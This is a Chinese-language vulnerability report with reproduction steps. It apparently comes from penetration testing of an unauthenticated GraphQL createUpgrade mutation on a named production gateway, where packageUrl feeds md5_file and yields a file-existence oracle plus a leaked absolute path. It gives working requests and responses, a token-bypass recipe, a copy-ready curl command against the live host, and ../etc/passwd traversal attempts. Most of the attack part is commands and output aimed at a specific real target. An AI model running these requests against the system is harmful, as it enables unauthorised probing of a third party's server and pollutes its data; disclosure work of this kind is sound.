# DCD GraphQL createUpgrade.packageUrl 任意文件读取原语（md5_file 路径拼接）+ 服务器绝对路径泄露

## 漏洞本质
无鉴权 mutation `createUpgrade` 的 `packageUrl` 参数被服务端直接拼接到绝对路径执行：
```
md5_file("/kingchannels/project/dcd/dotnet/dotnet_transfer/wwwroot" + packageUrl)
```
构成文件系统读原语（file-existence oracle）：
- 文件存在 → md5_file 成功计算 md5 并创建记录，返回 Success:true + 新记录 Id
- 文件不存在 → PHP 报错回显完整绝对路径（泄露 DCD .NET 应用 web 根 /kingchannels/project/dcd/dotnet/dotnet_transfer/wwwroot）

路径穿越 `../` 被上游 nginx/WAF 拦截（404），故实际影响为「文件存在性 oracle + 绝对路径泄露」，非完整任意文件内容读取。

## 前置条件
- 无需任何账号/登录态/有效 token（签名校验失效，token 传任意值 x 即过，仅 Nonce 每次需随机）
- Content-Type: application/x-www-form-urlencoded
- 公共参数：BridgePlatformName=aqrcloud_web&appid=142&apiversion=1.0&platform=web&Nonce=<随机uuid>&timestamp=<unix秒/UTC时间>&token=x
- 每个请求换新 Nonce（复用旧 Nonce 返回 Code 13）
- 目标入口：https://dcdgateway.keledge.com/transfer/dcd/php/graphql

## 请求与判据

### ① 正向控制：文件存在 → md5_file 成功
query=mutation{createUpgrade(packageUrl:"/index.html"){Id}}
响应：HTTP 200
{"Success":true,"Code":200,"Data":{"createUpgrade":{"Id":"1569996350588719104"}}}
判据：Success:true 且返回新记录 Id = 服务端确实按传入路径拼接后读取了文件系统并计算 md5。

### ② 负向：文件不存在 → 回显绝对路径（存在性 oracle）
query=mutation{createUpgrade(packageUrl:"/favicon.ico"){Id}}
响应：HTTP 500
{"Description":"md5_file(/kingchannels/project/dcd/dotnet/dotnet_transfer/wwwroot/favicon.ico): Failed to open stream: No such file or directory"}
判据：回显完整绝对路径 + 文件存在性 oracle。

### ③ 路径穿越被拦
query=mutation{createUpgrade(packageUrl:"../../../../../../etc/passwd"){Id}}
响应：nginx 404 Not Found (HTML 页)
（多种编码变体含反斜杠 / %2e 均 404）

## curl 复现
curl -sk -X POST 'https://dcdgateway.keledge.com/transfer/dcd/php/graphql' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'operationName=createUpgrade' \
  --data-urlencode 'query=mutation{createUpgrade(packageUrl:"/index.html"){Id}}' \
  --data-urlencode 'variables={}' \
  --data-urlencode 'BridgePlatformName=aqrcloud_web' \
  --data-urlencode 'appid=142' \
  --data-urlencode 'apiversion=1.0' \
  --data-urlencode 'platform=web' \
  --data-urlencode "Nonce=$(cat /proc/sys/kernel/random/uuid)" \
  --data-urlencode 'timestamp=<unix秒>' \
  --data-urlencode 'token=x'

## 失败常见原因
- 复用旧 Nonce → Code 13（Nonce 防重放），必须换新 UUID
- 缺公共参数或 token → 参数/签名校验失败
- Content-Type 不是 application/x-www-form-urlencoded → 参数解析失败
- packageUrl 含 `../` → nginx/WAF 404（路径穿越被上游拦截，不要指望直接读 /etc/passwd）
- 正向请求会真实创建一条 Upgrade 记录（Id 递增），重复打会污染数据，验证后注意停用/还原